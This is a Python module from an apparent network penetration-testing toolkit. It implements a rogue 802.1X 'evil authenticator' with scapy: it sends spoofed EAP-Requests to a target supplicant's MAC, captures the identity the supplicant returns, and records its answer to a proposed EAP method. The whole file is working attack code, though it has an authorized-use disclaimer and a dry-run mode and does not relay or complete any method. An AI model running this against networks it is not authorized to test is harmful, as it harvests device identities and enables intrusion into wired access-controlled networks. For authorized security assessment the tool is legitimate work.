"""EAP evil authenticator: offer an 802.1X authenticator role to a supplicant, and record its answers.

A supplicant starts an 802.1X exchange with whichever authenticator answers it, and an EAP
method is only as trustworthy as the server behind the authenticator. A supplicant that does not
check the server answers an EAP-Request from any device on the segment, so a device that offers
the authenticator role collects what the supplicant sends: its identity first, then its answer to
the method the fake authenticator proposes.

This module plays the authenticator side from the operator's port, towards one supplicant MAC:

  1. send EAP-Request/Identity to the supplicant and wait for its EAP-Response/Identity;
  2. send an EAP-Request for the method the operator chooses (EAP-TLS, type 13, by default);
  3. wait for the supplicant's answer and record its type.

It does not relay the exchange to a real authenticator, and it does not complete any method.
The effect to measure is whether the supplicant answers the fake authenticator, and what it sends
first. A relay between two links is not implemented here. The module does not decide whether an
answer is a finding.

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import threading
import time
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import AsyncSniffer, Ether, sendp
from scapy.layers.eap import EAP, EAPOL
from scapy.packet import Packet

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command
from macabre.attacks.eapol_identity_spoofing import (
    EAP_REQUEST,
    EAP_RESPONSE,
    EAP_TYPE_IDENTITY,
    ETHERTYPE_EAPOL,
)
from macabre.attacks.eap_downgrade_weak_method import MAX_METHOD_TYPE, MIN_METHOD_TYPE

EAP_TYPE_TLS = 13
MAX_TIMEOUT_SECONDS = 10.0


@dataclass(frozen=True)
class EapEvilAuthenticatorConfig:
    iface: str                          # attacker interface, on the segment with the supplicant
    target_mac: str                     # the supplicant's MAC (required)
    identity_request_id: int = 1        # identifier of the EAP-Request/Identity
    method_type: int = EAP_TYPE_TLS     # method the fake authenticator proposes
    response_timeout: float = 3.0       # seconds to wait for each answer
    dry_run: bool = False               # build frames but do not send them

    def __post_init__(self) -> None:
        normalize_unicast_mac(self.target_mac)
        if not 0 <= self.identity_request_id <= 255:
            raise ValueError("The identifier must be between 0 and 255.")
        if not MIN_METHOD_TYPE <= self.method_type <= MAX_METHOD_TYPE:
            raise ValueError(f"The method type must be between {MIN_METHOD_TYPE} and {MAX_METHOD_TYPE}.")
        if not 0 < self.response_timeout <= MAX_TIMEOUT_SECONDS:
            raise ValueError(f"Response timeout must be between 0 and {MAX_TIMEOUT_SECONDS:g} seconds.")


@dataclass
class EapEvilAuthenticatorStats:
    sender_mac: str = ""
    identity: str | None = None         # identity the supplicant answered with, if it answered
    method_answer_type: int | None = None  # type of the supplicant's answer to the method request
    status: str = ""


def build_request(source_mac: str, target_mac: str, eap_id: int, eap_type: int) -> Packet:
    """EAP-Request of `eap_type` from the fake authenticator `source_mac` to the supplicant `target_mac`."""
    return (
        Ether(src=normalize_unicast_mac(source_mac), dst=normalize_unicast_mac(target_mac), type=ETHERTYPE_EAPOL)
        / EAPOL(version=2, type=0)
        / EAP(code=EAP_REQUEST, id=eap_id, type=eap_type)
    )


def is_response_from(packet: Packet, target_mac: str) -> bool:
    return (
        packet.haslayer(EAP)
        and packet.haslayer(Ether)
        and packet[Ether].src.lower() == target_mac.lower()
        and packet[EAP].code == EAP_RESPONSE
    )


def wait_for_response(iface: str, target_mac: str, timeout: float) -> tuple[int, int, bytes] | None:
    """(identifier, type, data) of the first EAP-Response from `target_mac`, or None on timeout.

    The data is the bytes after the 5-byte EAP header, read from the wire, because scapy does not
    expose the data of every EAP type as a layer.
    """
    found: list[tuple[int, int, bytes]] = []

    def got(packet: Packet) -> None:
        raw = bytes(packet[EAP])
        found.append((packet[EAP].id, packet[EAP].type, raw[5:]))

    sniffer = AsyncSniffer(
        iface=iface,
        promisc=True,
        lfilter=lambda p: is_response_from(p, target_mac),
        prn=got,
        store=False,
    )
    sniffer.start()
    deadline = time.monotonic() + timeout
    while not found and time.monotonic() < deadline:
        time.sleep(0.05)
    sniffer.stop()
    return found[0] if found else None


def run_eap_evil_authenticator(
    config: EapEvilAuthenticatorConfig,
    stop_event: threading.Event,
    on_progress: Callable[[EapEvilAuthenticatorStats], None],
    run: Runner | None = None,
    wait: Callable[..., tuple[int, int, bytes] | None] | None = None,
    send: Callable[..., Any] | None = None,
) -> EapEvilAuthenticatorStats:
    """Send the identity request, then the method request, recording the supplicant's answers."""
    run = run or run_command
    wait = wait or wait_for_response
    send = send or sendp

    if config.dry_run:
        stats = EapEvilAuthenticatorStats(
            status=(
                f"Dry run: would send an EAP-Request/Identity and an EAP-Request for type "
                f"{config.method_type} to {config.target_mac}. Nothing sent."
            ),
        )
        on_progress(replace(stats))
        return stats

    sender_mac = read_interface_mac(config.iface, run)
    stats = EapEvilAuthenticatorStats(sender_mac=sender_mac)
    if stop_event.is_set():
        return stats

    send(build_request(sender_mac, config.target_mac, config.identity_request_id, EAP_TYPE_IDENTITY),
         iface=config.iface, verbose=False)
    answer = wait(config.iface, config.target_mac, config.response_timeout)
    if answer is None or answer[1] != EAP_TYPE_IDENTITY:
        stats.status = "No EAP-Response/Identity from the supplicant. Nothing else sent."
        on_progress(replace(stats))
        return stats
    stats.identity = answer[2].decode("utf-8", "replace")
    on_progress(replace(stats))

    if stop_event.is_set():
        return stats
    method_id = (config.identity_request_id + 1) & 0xFF
    send(build_request(sender_mac, config.target_mac, method_id, config.method_type),
         iface=config.iface, verbose=False)
    method_answer = wait(config.iface, config.target_mac, config.response_timeout)
    if method_answer is None:
        stats.status = f"The supplicant answered the identity but not the type {config.method_type} request."
        on_progress(replace(stats))
        return stats
    stats.method_answer_type = method_answer[1]
    stats.status = (
        f"The supplicant answered identity '{stats.identity}' and then the type {config.method_type} request "
        f"with EAP type {method_answer[1]}."
    )
    on_progress(replace(stats))
    return stats
